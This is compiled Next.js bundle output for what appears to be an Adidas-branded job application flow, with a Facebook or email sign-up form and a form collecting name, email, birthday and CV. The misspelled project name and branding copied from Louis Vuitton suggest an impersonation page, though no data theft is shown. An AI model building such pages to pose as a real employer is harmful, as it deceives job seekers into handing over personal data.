                    isFacebookLoading && /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])(__TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$components$2f$ui$2f$LoadingSpinner$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["default"], {}, void 0, false, {
                        fileName: "[project]/Desktop/addidas - frontend/components/common/ActualForm.js",
                        lineNumber: 46,
                        columnNumber: 31
                    }, this),
                    FacebookLogo && !isFacebookLoading && /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])(__TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$next$2f$image$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["default"], {
                        src: FacebookLogo,
                        alt: "Facebook Logo",
                        width: 20,
                        height: 20,
                        style: {
                            color: "#1877F2"
                        }
                    }, void 0, false, {
                        fileName: "[project]/Desktop/addidas - frontend/components/common/ActualForm.js",
                        lineNumber: 48,
                        columnNumber: 11
                    }, this),
                    isFacebookLoading ? "Connecting with Facebook..." : "Continue with Facebook"
                ]
            }, void 0, true, {
                fileName: "[project]/Desktop/addidas - frontend/components/common/ActualForm.js",
                lineNumber: 35,
                columnNumber: 7
            }, this),
            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("div", {
                className: "relative flex items-center justify-center w-full before:content-[''] before:absolute before:top-1/2 before:left-0 before:right-0 before:border-t before:border-gray-300",
                children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("span", {
                    className: "relative px-4 bg-gray-50 text-gray-500 text-sm",
                    children: "or"
                }, void 0, false, {
                    fileName: "[project]/Desktop/addidas - frontend/components/common/ActualForm.js",
                    lineNumber: 62,
                    columnNumber: 9
                }, this)
            }, void 0, false, {
                fileName: "[project]/Desktop/addidas - frontend/components/common/ActualForm.js",
                lineNumber: 61,
                columnNumber: 7
            }, this),
            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("div", {
                className: "flex flex-col gap-1.5 w-full",
                children: [
                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("label", {
                        htmlFor: "email-input",
                        className: "w-[95%] md:w-[80%] mx-auto text-gray-700 text-sm font-medium text-left",
                        children: "Email Address"
                    }, void 0, false, {
                        fileName: "[project]/Desktop/addidas - frontend/components/common/ActualForm.js",
                        lineNumber: 68,
                        columnNumber: 9
                    }, this),
                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("input", {
                        id: "email-input",
                        type: "email",
                        placeholder: "Enter your personal email",
                        value: BusinessEmail,
                        onChange: (e)=>setBusinessEmail(e.target.value),
                        disabled: isLoading,
                        "aria-invalid": !!BusinessEmailError,
                        "aria-describedby": BusinessEmailError ? "email-error" : undefined,
                        className: `w-[95%] md:w-[80%] mx-auto py-3 md:py-4 px-4 rounded-lg border border-gray-300 bg-white text-gray-900 text-sm box-border placeholder-gray-400 focus:border-red-500 focus:shadow-[0_0_0_2px_rgba(239,68,68,0.2)] focus:outline-none transition-all duration-200 ${isLoading ? "opacity-60 cursor-not-allowed" : "hover:border-gray-400"}`
                    }, void 0, false, {
                        fileName: "[project]/Desktop/addidas - frontend/components/common/ActualForm.js",
                        lineNumber: 74,
                        columnNumber: 9
                    }, this),
                    BusinessEmailError && /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("div", {
                        id: "email-error",
                        className: "text-red-500 text-xs mt-1 font-medium",
                        children: BusinessEmailError
                    }, void 0, false, {
                        fileName: "[project]/Desktop/addidas - frontend/components/common/ActualForm.js",
                        lineNumber: 90,
                        columnNumber: 11
                    }, this)
                ]
            }, void 0, true, {
                fileName: "[project]/Desktop/addidas - frontend/components/common/ActualForm.js",
                lineNumber: 67,
                columnNumber: 7
            }, this),
            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("button", {
                onClick: handleContinueWithEmail,
                disabled: isLoading,
                className: `bg-red-600 border-none w-[95%] md:w-[80%] mx-auto text-white text-sm font-medium py-3 md:py-4 px-6 rounded-lg flex items-center justify-center gap-3 cursor-pointer transition-all duration-200 ease-in-out mt-1 md:mt-2 min-h-[48px] md:min-h-[52px] ${isLoading ? "opacity-60 cursor-not-allowed" : "hover:bg-red-700"}`,
                children: [
                    isEmailLoading && /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])(__TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$components$2f$ui$2f$LoadingSpinner$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["default"], {}, void 0, false, {
                        fileName: "[project]/Desktop/addidas - frontend/components/common/ActualForm.js",
                        lineNumber: 106,
                        columnNumber: 28
                    }, this),
                    isEmailLoading ? "Creating Account..." : "Get Started"
                ]
            }, void 0, true, {
                fileName: "[project]/Desktop/addidas - frontend/components/common/ActualForm.js",
                lineNumber: 99,
                columnNumber: 7
            }, this),
            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("div", {
                className: "text-center mt-2",
                children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("p", {
                    className: "text-gray-600 text-xs leading-relaxed",
                    children: "By continuing, you'll begin the application process for this career opportunity and agree to our privacy policy and terms of service. We'll guide you through each step of the application process."
                }, void 0, false, {
                    fileName: "[project]/Desktop/addidas - frontend/components/common/ActualForm.js",
                    lineNumber: 111,
                    columnNumber: 9
                }, this)
            }, void 0, false, {
                fileName: "[project]/Desktop/addidas - frontend/components/common/ActualForm.js",
                lineNumber: 110,
                columnNumber: 7
            }, this)
        ]
    }, void 0, true, {
        fileName: "[project]/Desktop/addidas - frontend/components/common/ActualForm.js",
        lineNumber: 19,
        columnNumber: 5
    }, this);
}
const __TURBOPACK__default__export__ = ActualForm;
}),
"[externals]/styled-jsx/style.js [external] (styled-jsx/style.js, cjs)", ((__turbopack_context__, module, exports) => {

const mod = __turbopack_context__.x("styled-jsx/style.js", () => require("styled-jsx/style.js"));

module.exports = mod;
}),
"[externals]/fs [external] (fs, cjs)", ((__turbopack_context__, module, exports) => {

const mod = __turbopack_context__.x("fs", () => require("fs"));

module.exports = mod;
}),
"[externals]/stream [external] (stream, cjs)", ((__turbopack_context__, module, exports) => {

const mod = __turbopack_context__.x("stream", () => require("stream"));

module.exports = mod;
}),
"[externals]/zlib [external] (zlib, cjs)", ((__turbopack_context__, module, exports) => {

const mod = __turbopack_context__.x("zlib", () => require("zlib"));

module.exports = mod;
}),
"[project]/Desktop/addidas - frontend/components/frriSpecific/ApplicationComplete.js [ssr] (ecmascript)", ((__turbopack_context__) => {
"use strict";

__turbopack_context__.s([
    "default",
    ()=>__TURBOPACK__default__export__
]);
var __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__ = __turbopack_context__.i("[externals]/react/jsx-dev-runtime [external] (react/jsx-dev-runtime, cjs)");
var __TURBOPACK__imported__module__$5b$externals$5d2f$styled$2d$jsx$2f$style$2e$js__$5b$external$5d$__$28$styled$2d$jsx$2f$style$2e$js$2c$__cjs$29$__ = __turbopack_context__.i("[externals]/styled-jsx/style.js [external] (styled-jsx/style.js, cjs)");
var __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__ = __turbopack_context__.i("[externals]/react [external] (react, cjs)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$next$2f$router$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/node_modules/next/router.js [ssr] (ecmascript)");
;
;
;
;
const ApplicationComplete = ()=>{
    const router = (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$next$2f$router$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["useRouter"])();
    const [formData, setFormData] = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useState"])({
        firstName: "",
        lastName: "",
        email: "",
        birthday: "",
        cvFile: null
    });
    const [errors, setErrors] = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useState"])({});
    const [showSuccessModal, setShowSuccessModal] = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useState"])(false);
    const handleInputChange = (e)=>{
        const { name, value } = e.target;
        setFormData((prev)=>({
                ...prev,
                [name]: value
            }));
        // Clear error when user starts typing
        if (errors[name]) {
            setErrors((prev)=>({
                    ...prev,
                    [name]: ""
                }));
        }
    };
    const handleFileChange = (e)=>{
        const file = e.target.files[0];
        if (file) {
            // Check file type
            const validTypes = [
                '.pdf',
                '.doc',
                '.docx'
            ];
            const fileExtension = '.' + file.name.split('.').pop().toLowerCase();
            if (!validTypes.includes(fileExtension)) {
                setErrors((prev)=>({
                        ...prev,
                        cvFile: "Please upload a PDF or Word document"
                    }));
                return;
            }
            // Check file size (5MB max)
            if (file.size > 5 * 1024 * 1024) {
                setErrors((prev)=>({
                        ...prev,
                        cvFile: "File size must be less than 5MB"
                    }));
                return;
            }
            setFormData((prev)=>({
                    ...prev,
                    cvFile: file
                }));
            setErrors((prev)=>({
                    ...prev,
                    cvFile: ""
                }));
        }
    };
    const validateForm = ()=>{
        const newErrors = {};
        if (!formData.firstName.trim()) {
            newErrors.firstName = "First name is required";
        }
        if (!formData.lastName.trim()) {
            newErrors.lastName = "Last name is required";
        }
        if (!formData.email.trim()) {
            newErrors.email = "Email is required";
        } else if (!/\S+@\S+\.\S+/.test(formData.email)) {
            newErrors.email = "Please enter a valid email";
        }
        if (!formData.birthday) {
            newErrors.birthday = "Birthday is required";
        }
        setErrors(newErrors);
        return Object.keys(newErrors).length === 0;
    };
    const handleSubmit = (e)=>{
        e.preventDefault();
        if (validateForm()) {
            // Show success modal
            setShowSuccessModal(true);
        }
    };
    const handleDoneClick = ()=>{
        setShowSuccessModal(false);
        router.push('https://www.adidas.com/');
    };
    return /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])(__TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["Fragment"], {
        children: [
            showSuccessModal && /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("div", {
                className: "jsx-a7b4711c56bf31f7" + " " + "fixed inset-0 z-50 flex items-center justify-center p-4 backdrop-blur-sm bg-black/40",
                children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("div", {
                    className: "jsx-a7b4711c56bf31f7" + " " + "relative bg-white/10 backdrop-blur-[15px] border border-white/30 rounded-xl sm:rounded-2xl p-6 sm:p-10 md:p-14 max-w-lg w-full animate-slide-up",
                    children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("div", {
                        className: "jsx-a7b4711c56bf31f7" + " " + "flex flex-col items-center text-center",
                        children: [
                            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("div", {
                                className: "jsx-a7b4711c56bf31f7" + " " + "relative w-16 h-16 sm:w-20 sm:h-20 md:w-24 md:h-24 mb-4 sm:mb-6",
                                children: [
                                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("div", {
                                        className: "jsx-a7b4711c56bf31f7" + " " + "absolute inset-0 rounded-full bg-white opacity-20 animate-ping"
                                    }, void 0, false, {
                                        fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/ApplicationComplete.js",
                                        lineNumber: 102,
                                        columnNumber: 17
                                    }, ("TURBOPACK compile-time value", void 0)),
                                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("div", {
                                        className: "jsx-a7b4711c56bf31f7" + " " + "relative w-16 h-16 sm:w-20 sm:h-20 md:w-24 md:h-24 rounded-full bg-white/20 backdrop-blur-[15px] border-2 border-white/50 flex items-center justify-center",
                                        children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("svg", {
                                            fill: "none",
                                            stroke: "currentColor",
                                            viewBox: "0 0 24 24",
                                            className: "jsx-a7b4711c56bf31f7" + " " + "w-8 h-8 sm:w-10 sm:h-10 md:w-12 md:h-12 text-white animate-check",
                                            children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("path", {
                                                strokeLinecap: "round",
                                                strokeLinejoin: "round",
                                                strokeWidth: 3,
                                                d: "M5 13l4 4L19 7",
                                                className: "jsx-a7b4711c56bf31f7"
                                            }, void 0, false, {
                                                fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/ApplicationComplete.js",
                                                lineNumber: 105,
                                                columnNumber: 21
                                            }, ("TURBOPACK compile-time value", void 0))
                                        }, void 0, false, {
                                            fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/ApplicationComplete.js",
                                            lineNumber: 104,
                                            columnNumber: 19
                                        }, ("TURBOPACK compile-time value", void 0))
                                    }, void 0, false, {
                                        fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/ApplicationComplete.js",
                                        lineNumber: 103,
                                        columnNumber: 17
                                    }, ("TURBOPACK compile-time value", void 0))
                                ]
                            }, void 0, true, {
                                fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/ApplicationComplete.js",
                                lineNumber: 101,
                                columnNumber: 15
                            }, ("TURBOPACK compile-time value", void 0)),
                            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("h3", {
                                className: "jsx-a7b4711c56bf31f7" + " " + "text-2xl sm:text-3xl md:text-4xl font-bold text-white mb-3 sm:mb-4 uppercase tracking-wide font-[probold]",
                                children: "Application Submitted!"
                            }, void 0, false, {
                                fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/ApplicationComplete.js",
                                lineNumber: 110,
                                columnNumber: 15
                            }, ("TURBOPACK compile-time value", void 0)),
                            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("p", {
                                className: "jsx-a7b4711c56bf31f7" + " " + "text-white text-base sm:text-lg mb-2 sm:mb-3 font-semibold font-[bold]",
                                children: "Thank you for applying to Adidas"
                            }, void 0, false, {
                                fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/ApplicationComplete.js",
                                lineNumber: 114,
                                columnNumber: 15
                            }, ("TURBOPACK compile-time value", void 0)),
                            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("p", {
                                className: "jsx-a7b4711c56bf31f7" + " " + "text-white/80 text-sm sm:text-base mb-6 sm:mb-8 max-w-md font-[regular]",
                                children: "Your application has been received successfully. Our recruitment team will review it and get back to you soon."
                            }, void 0, false, {
                                fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/ApplicationComplete.js",
                                lineNumber: 118,
                                columnNumber: 15
                            }, ("TURBOPACK compile-time value", void 0)),
                            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("button", {
                                onClick: handleDoneClick,
                                className: "jsx-a7b4711c56bf31f7" + " " + "font-[probold] rounded-full backdrop-blur-[15px] bg-black/20 border border-white text-white text-sm sm:text-base font-bold py-3 sm:py-4 px-8 sm:px-10 hover:ring-1 hover:ring-white/70 active:scale-[0.98] transition-all duration-200 uppercase tracking-wide",
                                children: "Done"
                            }, void 0, false, {
                                fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/ApplicationComplete.js",
                                lineNumber: 122,
                                columnNumber: 15
                            }, ("TURBOPACK compile-time value", void 0))
                        ]
                    }, void 0, true, {
                        fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/ApplicationComplete.js",
                        lineNumber: 99,
                        columnNumber: 13
                    }, ("TURBOPACK compile-time value", void 0))
                }, void 0, false, {
                    fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/ApplicationComplete.js",
                    lineNumber: 98,
                    columnNumber: 11
                }, ("TURBOPACK compile-time value", void 0))
            }, void 0, false, {
                fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/ApplicationComplete.js",
                lineNumber: 97,
                columnNumber: 9
            }, ("TURBOPACK compile-time value", void 0)),
            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])(__TURBOPACK__imported__module__$5b$externals$5d2f$styled$2d$jsx$2f$style$2e$js__$5b$external$5d$__$28$styled$2d$jsx$2f$style$2e$js$2c$__cjs$29$__["default"], {
                id: "a7b4711c56bf31f7",
                children: "@keyframes slide-up{0%{opacity:0;transform:translateY(30px)}to{opacity:1;transform:translateY(0)}}@keyframes check{0%{stroke-dasharray:0 100;stroke-dashoffset:0}to{stroke-dasharray:100 0;stroke-dashoffset:0}}.animate-slide-up.jsx-a7b4711c56bf31f7{animation:.4s cubic-bezier(.16,1,.3,1) slide-up}.animate-check.jsx-a7b4711c56bf31f7{animation:.6s ease-out .2s backwards check}"
            }, void 0, false, void 0, ("TURBOPACK compile-time value", void 0)),
            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("section", {
                className: "jsx-a7b4711c56bf31f7" + " " + "relative w-full min-h-screen py-8 sm:py-12 md:py-16 lg:py-20 px-4 sm:px-6 md:px-8 overflow-hidden",
                children: [
                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("video", {
                        autoPlay: true,
                        muted: true,
                        loop: true,
                        playsInline: true,
                        className: "jsx-a7b4711c56bf31f7" + " " + "absolute inset-0 w-full h-full object-cover",
                        children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("source", {
                            src: "/Video/video1.mp4",
                            type: "video/mp4",
                            className: "jsx-a7b4711c56bf31f7"
                        }, void 0, false, {
                            fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/ApplicationComplete.js",
                            lineNumber: 174,
                            columnNumber: 11
                        }, ("TURBOPACK compile-time value", void 0))
                    }, void 0, false, {
                        fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/ApplicationComplete.js",
                        lineNumber: 167,
                        columnNumber: 9
                    }, ("TURBOPACK compile-time value", void 0)),
                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("div", {
                        className: "jsx-a7b4711c56bf31f7" + " " + "absolute inset-0 bg-black/40"
                    }, void 0, false, {
                        fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/ApplicationComplete.js",
                        lineNumber: 178,
                        columnNumber: 9
                    }, ("TURBOPACK compile-time value", void 0)),
                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("div", {
                        className: "jsx-a7b4711c56bf31f7" + " " + "relative z-10 w-full max-w-full sm:max-w-xl md:max-w-2xl mx-auto lg:px-4 max-lg:px-0",
                        children: [
                            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("div", {
                                className: "jsx-a7b4711c56bf31f7" + " " + "flex flex-col items-center justify-center text-center mb-4 sm:mb-6 md:mb-8 mt-16 sm:mt-0",
                                children: [
                                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("div", {
                                        className: "jsx-a7b4711c56bf31f7" + " " + "items-center justify-center mx-auto mb-3 sm:mb-4",
                                        children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("svg", {
                                            role: "img",
                                            viewBox: "0 0 283.46 60.66",
                                            version: "1.1",
                                            focusable: "false",
                                            xmlns: "http://www.w3.org/2000/svg",
                                            xmlnsXlink: "http://www.w3.org/1999/xlink",
                                            "aria-label": "Find your next job and build your career at Louis Vuitton by applying on our recruitment website",
                                            "aria-hidden": "true",
                                            className: "jsx-a7b4711c56bf31f7" + " " + "w-32 md:w-[8.25rem] h-[2.5rem] ",
                                            children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("g", {
                                                stroke: "none",
                                                strokeWidth: "1",
                                                fill: "#ffffff",
                                                fillRule: "evenodd",
                                                className: "jsx-a7b4711c56bf31f7",
                                                children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("g", {
                                                    className: "jsx-a7b4711c56bf31f7",
                                                    children: [
                                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("g", {
                                                            className: "jsx-a7b4711c56bf31f7",
                                                            children: [
                                                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("polygon", {
                                                                    points: "282.91 .55 279.29 .55 278.74 1.1 278.74 18.35 260.39 0 259.84 .55 259.84 28.35 260.39 28.9 264.02 28.9 264.57 28.35 264.57 10.87 282.6 28.9 283.46 28.9 283.46 1.1 282.91 .55",
                                                                    className: "jsx-a7b4711c56bf31f7" + " " + "cls-1"
                                                                }, void 0, false, {
                                                                    fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/ApplicationComplete.js",
                                                                    lineNumber: 187,
                                                                    columnNumber: 23
                                                                }, ("TURBOPACK compile-time value", void 0)),
                                                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("polygon", {
                                                                    points: "192.13 1.1 192.13 5.28 196.85 5.28 196.85 28.9 201.57 28.9 201.57 5.28 205.75 5.28 206.3 4.72 206.3 .55 192.68 .55 192.13 1.1",
                                                                    className: "jsx-a7b4711c56bf31f7" + " " + "cls-1"
                                                                }, void 0, false, {
                                                                    fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/ApplicationComplete.js",
                                                                    lineNumber: 188,
                                                                    columnNumber: 23
                                                                }, ("TURBOPACK compile-time value", void 0)),
                                                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("polygon", {
                                                                    points: "209.45 1.1 209.45 5.28 214.17 5.28 214.17 28.9 218.9 28.9 218.9 5.28 223.07 5.28 223.62 4.72 223.62 .55 210 .55 209.45 1.1",
                                                                    className: "jsx-a7b4711c56bf31f7" + " " + "cls-1"
                                                                }, void 0, false, {
                                                                    fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/ApplicationComplete.js",
                                                                    lineNumber: 189,
                                                                    columnNumber: 23
                                                                }, ("TURBOPACK compile-time value", void 0)),
                                                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("polygon", {
                                                                    points: "4.72 .55 .55 .55 0 1.1 0 28.9 14.17 28.9 14.17 24.17 4.72 24.17 4.72 .55",
                                                                    className: "jsx-a7b4711c56bf31f7" + " " + "cls-1"
                                                                }, void 0, false, {
                                                                    fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/ApplicationComplete.js",
                                                                    lineNumber: 190,
                                                                    columnNumber: 23
                                                                }, ("TURBOPACK compile-time value", void 0)),
                                                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("path", {
